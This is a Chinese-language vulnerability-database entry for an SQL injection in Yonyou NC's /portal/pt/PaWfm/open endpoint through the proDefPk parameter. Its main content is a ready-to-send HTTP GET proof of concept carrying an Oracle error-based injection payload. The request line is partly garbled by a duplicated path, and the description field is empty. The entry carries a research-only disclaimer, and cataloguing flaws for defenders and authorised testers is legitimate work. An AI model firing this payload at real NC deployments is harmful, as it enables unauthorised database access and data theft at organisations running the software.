---
title: 用友NC /portal/pt/PaWfm/open 路径 proDefPk 参数存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 用友
product: 用友NC
published: '2024-04-23'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/38213ded-7d30-444e-bfbc-bf6bd2bc34bc
biupoc_url: https://poc.biu.life/ti/-PBnD1DQ2C76JSbYv2otertm-YZvFxOpKtcY-qri1AVNK3A4EneZ4dAj5MRWSdPejIYFus9aFSTc_sgS6fnDBKuekc8hyh-zMoCO0rQtw6Cs3XXuWmzKaW4OHZ17G8E3O7fKrjc
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC%E6%8E%A5%E5%8F%A3PaWfm%E5%AD%98%E5%9C%A8sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/weixin_43861440/article/details/129252749
- https://cn-sec.com/archives/3112686.html
- https://blog.csdn.net/RestoreJustice/article/details/129735200
- https://bdziyi.com/55778/
---

# 用友NC /portal/pt/PaWfm/open 路径 proDefPk 参数存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-PBnD1DQ2C76JSbYv2otertm-YZvFxOpKtcY-qri1AVNK3A4EneZ4dAj5MRWSdPejIYFus9aFSTc_sgS6fnDBKuekc8hyh-zMoCO0rQtw6Cs3XXuWmzKaW4OHZ17G8E3O7fKrjc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：用友NC
- **收录日期**：2024-04-23
- **PoC 状态**：Public

## 描述

/

## PoC

```http
GET /portal/pt/PaWfm/openGET /portal/pt/PaWfm/open?pageId=login&proDefPk=1%27+AND+1931%3DUTL_INADDR.GET_HOST_ADDRESS%28CHR%28113%29%7C%7CCHR%28120%29%7C%7CCHR%28106%29%7C%7CCHR%28113%29%7C%7CCHR%28113%29%7C%7C%28SELECT+%28CASE+WHEN+%281931%3D1931%29+THEN+1+ELSE+0+END%29+FROM+DUAL%29%7C%7CCHR%28113%29%7C%7CCHR%28113%29%7C%7CCHR%2898%29%7C%7CCHR%28107%29%7C%7CCHR%28113%29%29--+bHkd HTTP/1.1
```

独立文件：[`pocs/2024/2024_用友nc-portal-pt-pawfm-open-路径-prodefpk-参数存在sql注入漏洞.http`](../../pocs/2024/2024_用友nc-portal-pt-pawfm-open-路径-prodefpk-参数存在sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/38213ded-7d30-444e-bfbc-bf6bd2bc34bc
- https://github.com/adysec/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC%E6%8E%A5%E5%8F%A3PaWfm%E5%AD%98%E5%9C%A8sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/weixin_43861440/article/details/129252749
- https://cn-sec.com/archives/3112686.html
- https://blog.csdn.net/RestoreJustice/article/details/129735200
- https://bdziyi.com/55778/
